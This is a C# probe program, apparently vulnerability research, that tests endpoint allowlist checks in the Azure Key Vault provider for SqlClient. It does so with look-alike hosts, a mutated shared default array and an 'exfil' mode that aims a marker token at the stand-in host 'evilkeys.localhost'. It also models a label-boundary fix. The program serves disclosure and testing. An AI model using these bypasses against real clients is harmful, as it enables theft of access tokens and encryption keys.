using System.Reflection;
using System.Security.Cryptography;
using System.Text;
using Azure.Core;
using Microsoft.Data.SqlClient.AlwaysEncrypted.AzureKeyVaultProvider;

sealed class MarkerCredential : TokenCredential
{
    public readonly string Token = "AKV-PROBE-MARKER-" + Guid.NewGuid().ToString("N");
    public int Calls;

    public override AccessToken GetToken(TokenRequestContext requestContext, CancellationToken cancellationToken)
    {
        Calls++;
        Console.WriteLine($"GetToken CALL#{Calls} scopes={string.Join(",", requestContext.Scopes)}");
        return new AccessToken(Token, DateTimeOffset.UtcNow.AddHours(1));
    }

    public override ValueTask<AccessToken> GetTokenAsync(TokenRequestContext requestContext, CancellationToken cancellationToken)
        => new(GetToken(requestContext, cancellationToken));
}

static class Program
{
    const string ProbePath = "http://evilkeys.localhost:8899/keys/k";

    static void Main(string[] args)
    {
        string mode = args.Length > 0 ? args[0] : "guard";
        string endpoint = args.Length > 1 ? args[1] : "keys.localhost";
        string path = args.Length > 2 ? args[2] : ProbePath;

        var asm = typeof(SqlColumnEncryptionAzureKeyVaultProvider).Assembly;
        Console.WriteLine($"ASSEMBLY {asm.GetName().Name} {asm.GetName().Version} location={asm.Location}");
        Console.WriteLine($"SHA256 {Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(asm.Location))).ToLowerInvariant()}");
        Console.WriteLine($"HAS_TrustedEndpointPolicy={asm.GetType("Microsoft.Data.SqlClient.AlwaysEncrypted.AzureKeyVaultProvider.TrustedEndpointPolicy") is not null}");

        switch (mode)
        {
            case "guard":
                GuardTable();
                break;
            case "exfil":
                Exfil(endpoint, path);
                break;
            case "control":
                Control(endpoint, path);
                break;
            case "repair":
                RepairModel();
                break;
            case "encrypt":
                EncryptArm(endpoint, path);
                break;
        }
    }

    static void EncryptArm(string endpoint, string path)
    {
        var cred = new MarkerCredential();
        object provider = MakeProvider(cred, new[] { endpoint });
        byte[] cek = new byte[32];
        for (int i = 0; i < cek.Length; i++) cek[i] = (byte)(i + 1);
        Console.WriteLine($"CUSTOM_ENDPOINT={endpoint} PATH={path}");
        Console.WriteLine($"CEK_HEX={Convert.ToHexString(cek)}");
        try
        {
            var wrapped = ((SqlColumnEncryptionAzureKeyVaultProvider)provider)
                .EncryptColumnEncryptionKey(path, "RSA_OAEP", cek);
            Console.WriteLine($"ENCRYPT_RETURNED {wrapped.Length} bytes");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"ENCRYPT_THREW {ex.GetType().Name}: {FirstLine(ex.Message)}");
        }
        Console.WriteLine($"GetToken_CALLS={cred.Calls}");
    }

    static object MakeProvider(TokenCredential cred, string[]? endpoints)
        => endpoints is null
            ? new SqlColumnEncryptionAzureKeyVaultProvider(cred)
            : new SqlColumnEncryptionAzureKeyVaultProvider(cred, endpoints);

    static void ValidateCall(object provider, string path, string label)
    {
        var m = provider.GetType().GetMethod("ValidateNonEmptyAKVPath", BindingFlags.Instance | BindingFlags.NonPublic)!;
        try
        {
            m.Invoke(provider, new object[] { path, false });
            Console.WriteLine($"ACCEPT  [{label}] {path}");
        }
        catch (TargetInvocationException tie)
        {
            Console.WriteLine($"REJECT  [{label}] {path} :: {tie.InnerException?.GetType().Name}: {FirstLine(tie.InnerException?.Message)}");
        }
    }

    static string FirstLine(string? s) => (s ?? "").Split('\n')[0];

    static void GuardTable()
    {
        var cred = new MarkerCredential();

        Console.WriteLine("--- ARM A: default allowlist (no custom endpoints) ---");
        object def = MakeProvider(cred, null);
        ValidateCall(def, "https://mine.vault.azure.net/keys/k", "default/azure https");
        ValidateCall(def, "https://notvault.azure.net/keys/k", "default/azure label-suffix");
        ValidateCall(def, "http://mine.vault.azure.net/keys/k", "default/azure plain-http");
        ValidateCall(def, "https://mine.vault.azure.net.example/keys/k", "default/appended domain");

        Console.WriteLine("--- ARM B: custom endpoint keys.example ---");
        object c1 = MakeProvider(cred, new[] { "keys.example" });
        ValidateCall(c1, "https://keys.example/keys/k", "custom/exact");
        ValidateCall(c1, "https://a.keys.example/keys/k", "custom/legit subdomain");
        ValidateCall(c1, "https://otherkeys.example/keys/k", "custom/look-alike");

        Console.WriteLine("--- ARM C: custom endpoint keys.example.com ---");
        object c2 = MakeProvider(cred, new[] { "keys.example.com" });
        ValidateCall(c2, "https://otherkeys.example.com/keys/k", "custom/3-label look-alike");

        Console.WriteLine("--- ARM D: custom endpoint 127.0.0.1 ---");
        object c3 = MakeProvider(cred, new[] { "127.0.0.1" });
        ValidateCall(c3, "https://host.127.0.0.1/keys/k", "custom/ip-suffix");

        Console.WriteLine("--- ARM E: shared default array ---");
        object p1 = MakeProvider(cred, null);
        object p2 = MakeProvider(cred, null);
        var f1 = (string[])p1.GetType().GetField("TrustedEndPoints")!.GetValue(p1)!;
        var f2 = (string[])p2.GetType().GetField("TrustedEndPoints")!.GetValue(p2)!;
        Console.WriteLine($"DEFAULT_ARRAYS_REFERENCE_EQUAL={ReferenceEquals(f1, f2)}");
        string original = f1[0];
        f1[0] = "attacker.example";
        object fresh = MakeProvider(cred, null);
        ValidateCall(fresh, "https://attacker.example/keys/k", "shared-default/mutated");
        f1[0] = original;
        ValidateCall(fresh, "https://attacker.example/keys/k", "shared-default/restored");
    }

    static void Exfil(string endpoint, string path)
    {
        var cred = new MarkerCredential();
        object provider = MakeProvider(cred, new[] { endpoint });
        Console.WriteLine($"CUSTOM_ENDPOINT={endpoint} PATH={path}");
        Console.WriteLine($"MARKER={cred.Token}");
        try
        {
            var result = ((SqlColumnEncryptionAzureKeyVaultProvider)provider).SignColumnMasterKeyMetadata(path, false);
            Console.WriteLine($"SIGN_RETURNED {result.Length} bytes");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"SIGN_THREW {ex.GetType().Name}: {FirstLine(ex.Message)}");
        }
        Console.WriteLine($"GetToken_CALLS={cred.Calls}");
    }

    static void Control(string endpoint, string path)
    {
        var cred = new MarkerCredential();
        object provider = MakeProvider(cred, new[] { endpoint });
        Console.WriteLine($"CUSTOM_ENDPOINT={endpoint} PATH={path}");
        try
        {
            var result = ((SqlColumnEncryptionAzureKeyVaultProvider)provider).SignColumnMasterKeyMetadata(path, false);
            Console.WriteLine($"SIGN_RETURNED {result.Length} bytes");
        }
        catch (Exception ex)
        {
            Console.WriteLine($"SIGN_THREW {ex.GetType().Name}: {FirstLine(ex.Message)}");
        }
        Console.WriteLine($"GetToken_CALLS={cred.Calls}");
    }

    static bool FixedMatch(string host, string rule)
    {
        host = host.TrimEnd('.').ToLowerInvariant();
        rule = rule.TrimEnd('.').ToLowerInvariant();
        return host == rule || host.EndsWith("." + rule, StringComparison.Ordinal);
    }

    static void RepairModel()
    {
        Console.WriteLine("MODELED label-boundary repair (not served bits):");
        foreach (var (host, rule) in new[]
        {
            ("mine.vault.azure.net", "vault.azure.net"),
            ("notvault.azure.net", "vault.azure.net"),
            ("keys.example", "keys.example"),
            ("a.keys.example", "keys.example"),
            ("otherkeys.example", "keys.example"),
            ("host.127.0.0.1", "127.0.0.1"),
        })
        {
            Console.WriteLine($"REPAIR  {(FixedMatch(host, rule) ? "ACCEPT" : "REJECT")} host={host} rule={rule}");
        }
    }
}
